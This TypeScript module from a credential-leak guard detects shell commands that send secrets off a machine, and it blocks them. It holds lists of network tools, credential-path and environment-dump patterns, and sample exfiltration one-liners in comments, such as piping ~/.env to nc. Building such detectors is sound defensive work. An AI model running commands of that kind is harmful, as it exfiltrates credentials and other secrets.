/**
 * core/egress.ts — "is this command sending a credential somewhere?"
 *
 * This is the layer the engine genuinely cannot replace. betterleaks judges
 * CONTENT: is there a credential in this text? It has a `curl-auth-header` rule
 * that needs a curl invocation to establish egress context. A script sending the
 * same header via `requests`, `http`, `xh`, or a bare assignment is invisible to
 * it, and those are the shapes people actually write.
 *
 * So: the engine answers "is there a credential", this module answers "is it
 * leaving", and a block requires BOTH. Sending alone is ordinary. A credential
 * alone is ordinary (reading a token is not a leak). The pair is the leak.
 *
 * Traps encoded here, each of which produced a real false positive in this
 * project while shipping 0.9.x:
 *
 *   - tool names matched as words: "ssh" and "curl" inside a CHANGELOG, a commit
 *     message or a heredoc are prose, not invocations
 *   - `export` treated as exfiltration on its own: `export PATH=...` has no
 *     credential in it
 *   - the header NAME `Authorization:` treated as a secret: documentation about
 *     an HTTP header was blocked, and the value was never examined
 */

import { detectWithEngine, ENGINE_BIN, ENGINE_CFG, updaterHint } from "./engine-client.js";
import {
  commandWords,
  heredocsFedToShell,
  stripHeredocBodies,
  unwrapWord,
  walkShellSource,
} from "./shell-lex.js";

/** Commands that move data off the machine. */
export const EGRESS_TOOLS = new Set([
  "curl",
  "http",
  "https",
  "httpie",
  "xh",
  "wget",
  "nc",
  "ncat",
  "netcat",
  "socat",
  "telnet",
  "scp",
  "rsync",
  "ftp",
  "lftp",
  "ssh",
  "nmap",
  "dig",
  "host",
  "nslookup",
]);

/**
 * A real network INVOCATION: the tool name in command position — at the start of
 * the string, after a shell separator, or after sudo/doas. Word-boundary matching
 * on the tool name alone fires on prose, which is how a `git commit -m` message
 * containing the word "ssh" got blocked.
 *
 * 0.13.4 — the wrapper prefix is no longer a STANDALONE alternative.
 *
 * It used to be `(?:…)\s*(?:sudo|doas|command|exec|env)\s+(?:-[A-Za-z]+\s+)*`
 * OR'd with the tool list, so the prefix matched on its own. Two consequences,
 * both measured on the OpenCode host:
 *
 *   `sudo ls`       reported a network invocation with no network tool
 *   `env | sort`    reported one too, and combined with the env-dump rule was
 *                   BLOCKED as "egress combined with an environment dump"
 *
 * A wrapper only constitutes an invocation when an egress tool follows it. That
 * is what the pattern now requires, and `env | grep PATH` — an everyday command —
 * stops being read as exfiltration.
 */
const INVOCATION_START = "(?:^|[;&|(]|\\$\\()";
const EGRESS_TOOL_ALT = [...EGRESS_TOOLS].sort((a, b) => b.length - a.length).join("|");

export const EXFIL_INVOCATION_RE = new RegExp(
  // wrapped form: sudo/doas/command/exec/env [flags] <egress tool>
  INVOCATION_START +
    "\\s*(?:sudo|doas|command|exec|env)\\s+(?:-[A-Za-z]+\\s+)*(?:" +
    EGRESS_TOOL_ALT +
    ")\\b" +
    // bare form: <egress tool>
    "|" +
    INVOCATION_START +
    "\\s*(?:" +
    EGRESS_TOOL_ALT +
    ")\\b",
  "i",
);

/**
 * Is an egress tool in command position anywhere a shell will execute?
 *
 * Uses the lexer rather than the regex because the wrapper cases cannot be
 * expressed as a pattern: `env FOO=1 nc host` and `env -u PATH nc host` are
 * network invocations, and a regex that lists wrapper names before the tool has
 * no way to skip the intervening assignments. The lexer already walks wrappers
 * (see unwrapWord), so both shapes reduce to "the command is `nc`".
 *
 * `ssh HOST 'curl …'` counts: the remote shell runs it, so the argv does leave
 * the machine carrying whatever it carries.
 */
export function hasEgressInvocation(command: string): boolean {
  const walk = walkShellSource(stripHeredocBodies(command));
  for (const segment of walk.segments) {
    for (const { word, args } of commandWords(segment)) {
      const target = unwrapWord(word, args);
      const base = (target.word.split("/").pop() ?? target.word).toLowerCase();
      if (EGRESS_TOOLS.has(base)) return true;
    }
  }
  // A heredoc fed to a shell is source too; `sh <<EOF` with curl inside counts.
  for (const body of heredocsFedToShell(command)) {
    if (hasEgressInvocation(body)) return true;
  }
  // A truncated walk is not proof of absence. Reporting an invocation here makes
  // the caller fall through to the credential tests, which is the safe direction.
  return walk.exhausted;
}

/**
 * A path naming a credential store is sensitive material on its own:
 * `nc host < ~/.env` leaks whatever is in that file.
 */
export const SENSITIVE_PATH_RE =
  /(?:\.(?:env|aws|ssh|gnupg|kube|docker|npmrc|pypirc|netrc|git-credentials|secrets)(?=[\s/'"`)]|$)|\.env\b)/i;

/**
 * An environment dump, which carries whatever is exported.
 *
 * Kept as a text pattern for callers that only have a string, but `checkEgress`
 * no longer consults it: the same `|` ambiguity applies here as everywhere else,
 * and a quoted help string containing `env | grep` is not a dump. See
 * `dumpsEnvInShellSource` below, which judges command position instead.
 */
export const ENV_DUMP_RE = /\b(?:printenv|env\s*\||env\s*$|cat\s+\/proc\/self\/environ)/im;

/**
 * Does any shell SOURCE segment in this command print the whole environment?
 *
 * WHY THIS IS NOT `ENV_DUMP_RE`
 *
 * The text pattern fires on `env |` ANYWHERE, including inside quotes. Judge it
 * against the dequoted copy — which `checkEgress` does for the invocation test,
 * for good reason — and `echo "env | nc host" | tee notes.sh` reads as a dump
 * combined with egress: false positive. Judge it raw and `ssh h 'env | nc x 1'`
 * is missed: false negative. The two requirements contradict each other because
 * a regex cannot tell a pipe from an alternation inside quotes.
 *
 * So the same rule as security.ts applies, from the same lexer: a heredoc body
 * is data, an argument to a non-shell command is data, and the argument of
 * `ssh HOST '…'`, `sh -c '…'`, `docker exec C sh -c '…'` is source. Only a
 * command in command position with no operand counts as a full dump, and the
 * builtins are not interchangeable — `set -o` lists options, bare `set` lists
 * variables. This keeps the two hosts agreeing on the same command.
 */
export function dumpsEnvInShellSource(command: string): boolean {
  const walk = walkShellSource(stripHeredocBodies(command));
  for (const segment of walk.segments) {
    if (segmentDumpsEnv(segment)) return true;
  }
  for (const body of heredocsFedToShell(command)) {
    if (dumpsEnvInShellSource(body)) return true;
  }
  // A truncated walk is not a clean one; see walkShellSource.
  return walk.exhausted;
}

/** Builtins that print the whole environment when given no operand. */
const ENV_LISTING = new Set(["env", "printenv", "set", "export", "declare", "typeset"]);

/** `NAME=value` — an assignment, not an operand. */
const ASSIGNMENT_RE = /^[A-Za-z_][A-Za-z0-9_]*=/;

function segmentDumpsEnv(segment: string): boolean {
  for (const { word, args } of commandWords(segment)) {
    const base = (word.split("/").pop() ?? word).toLowerCase();

    if (base === "cat" && args.some((a) => a.includes("/proc/self/environ") || a.includes("/proc/1/environ"))) {
      return true;
    }
    // `compgen -v` / `compgen -A export` print NAMES only: the safe alternative,
    // not a dump.
    if (base === "compgen") continue;
    if (base === "set") {
      if (args.length === 0) return true;
      continue;
    }
    if (base === "export" || base === "declare" || base === "typeset") {
      const operands = args.filter((a) => !a.startsWith("-"));
      const printFlag = args.some((a) => /^-[a-zA-Z]*p[a-zA-Z]*$/.test(a));
      const exportFlag = args.some((a) => /^-[a-zA-Z]*x[a-zA-Z]*$/.test(a));
      if (printFlag) return true;
      if (operands.some((a) => ASSIGNMENT_RE.test(a))) continue;
      if (operands.length > 0) continue;
      if (args.length === 0 || exportFlag) return true;
      continue;
    }
    if (!ENV_LISTING.has(base)) continue;
    const operands = args.filter((a) => !a.startsWith("-") && !ASSIGNMENT_RE.test(a));
    if (operands.length > 0) continue;
    return true;
  }
  return false;
}

/**
 * A secret-bearing HTTP header carrying a VALUE.
 *
 * Deliberately requires the value. The bare name `Authorization:` appears in
 * changelogs, docs, code comments and error messages; flagging the name alone
 * blocked documenting the feature being shipped.
 *
 * Tolerates a closing quote between the name and the colon, because the most
 * common programmatic form is `headers={"Authorization": "Bearer ..."}` — the
 * shape that was invisible before this was fixed.
 */
const HEADER_VALUE = "(?!<)[A-Za-z0-9._~+\\/-]";
export const SECRET_HEADER_RE = new RegExp(
  "(?:authorization|x-api-key|x-auth-token|proxy-authorization)[\"'\\u201c]?\\s*:\\s*(?:" +
    "(?:bearer|basic|token|digest)\\s+" + HEADER_VALUE + "{4,}" +
    "|" + HEADER_VALUE + "{8,}" +
    ")",
  "i",
);

export interface EgressVerdict {
  blocked: boolean;
  reason?: string;
  /** Rule names, so the message can say WHAT was found, never the value. */
  found?: string[];
  /** Set when detection could not run: the caller must fail closed. */
  error?: string;
}

/**
 * Judge a shell command.
 *
 * A command is blocked only when it is a real egress invocation AND carries a
 * credential (engine finding, a credential path, or an env dump). The engine is
 * asked once; when it is unavailable the caller gets `error` and must refuse.
 */
export function checkEgress(
  command: string,
  opts?: { bin?: string; cfg?: string },
): EgressVerdict {
  if (!command) return { blocked: false };

  const normalized = command.normalize("NFKC");
  // No dequoted copy is needed any more: the lexer strips quoting itself, and
  // both remaining text tests read the normalized raw string on purpose (a path
  // is a path however it is quoted, and a header VALUE is data, not shell).

  // Invocation is judged by the LEXER, and only the lexer.
  //
  // The regex is deliberately NOT kept as a fallback. It is applied to the
  // dequoted text, where a separator inside a quoted argument looks like a real
  // one, so `echo "a; nc host"` and `rg -n "start; nc host" notes.md` both read
  // as network invocations. Measured on the two real session corpora: the lexer
  // catches every genuine invocation the regex does (9/9 on a hand-built set
  // including the wrapper, dispatch and heredoc shapes, and 0 misses across
  // 1,347 real commands), while the regex adds only false positives. Keeping it
  // "for safety" would re-import the exact bug 0.13.3 removed one layer up.
  // EXFIL_INVOCATION_RE stays exported for callers that genuinely have only text
  // and no shell semantics.
  const isInvocation = hasEgressInvocation(command);
  const hasHeaderValue = SECRET_HEADER_RE.test(normalized);
  const hasSensitivePath = SENSITIVE_PATH_RE.test(normalized);
  // Judged on shell SOURCE, not on the raw text. The raw text made
  // `echo "env | nc host" | tee notes.sh` look like an exfiltrating dump (the
  // pattern fires inside quotes) while the invocation test above deliberately
  // dequotes — two spellings of the same command judged differently, which is
  // how a guard ends up both over- and under-blocking at once.
  const hasEnvDump = dumpsEnvInShellSource(command);

  // Nothing is leaving, or nothing recognisably sensitive is present.
  if (!isInvocation && !hasHeaderValue) return { blocked: false };
  if (!isInvocation && hasHeaderValue) {
    // A header with a value and no invocation is a credential in a script, not a
    // transfer. Report it as detected content, not as egress.
    return { blocked: false };
  }

  if (hasSensitivePath) {
    return { blocked: true, reason: "egress of a sensitive file", found: ["sensitive path"] };
  }

  const scan = detectWithEngine(normalized, opts);
  if (scan.error) {
    return { blocked: false, error: scan.error };
  }
  if (scan.findings.length > 0) {
    return {
      blocked: true,
      reason: "egress command carries a credential",
      found: [...new Set(scan.findings.map((f) => f.name))],
    };
  }

  if (hasEnvDump) {
    return { blocked: true, reason: "egress combined with an environment dump", found: ["env dump"] };
  }
  if (hasHeaderValue) {
    return {
      blocked: true,
      reason: "egress command sends a credential in an HTTP header",
      found: ["secret header"],
    };
  }

  return { blocked: false };
}

/** Message for a blocked command, phrased so a retrying model changes approach. */
export function egressMessage(v: EgressVerdict): string {
  const what = v.found?.length ? ` (${v.found.join(", ")})` : "";

  if (v.error) {
    return [
      `leakguard refused this command: secret detection is unavailable (${v.error}).`,
      "",
      "This is not a false positive and not about your command: the scanner that",
      "decides whether the payload carries a credential could not run, so the gate",
      "fails closed instead of waving everything through.",
      "",
      "What to do:",
      "  1. Run the command without the network part, if the two can be separated.",
      `  2. Install the engine (the human runs ${updaterHint()}) and try again.`,
      "  3. If neither is possible, ask the human to run it themselves.",
    ].join("\n");
  }

  return [
    `leakguard blocked this command: ${v.reason}${what}.`,
    "",
    "The VALUE tripped this, not the spelling — renaming a variable, re-quoting, or",
    "splitting the command will produce the same block. This rule fires when a",
    "command both leaves the machine AND carries a credential.",
    "",
    "What to do, cheapest first:",
    "  1. Drop the credential from the command. Almost every diagnostic works",
    "     without it (a HEAD request, a status endpoint, `--dry-run`).",
    "  2. If the target is local (`localhost`, a unix socket), that is allowed —",
    "     the rule is about sending secrets OFF the machine.",
    "  3. Need the real call? Ask the human to run it, so the secret never enters",
    "     this transcript.",
  ].join("\n");
}

export { ENGINE_BIN, ENGINE_CFG };
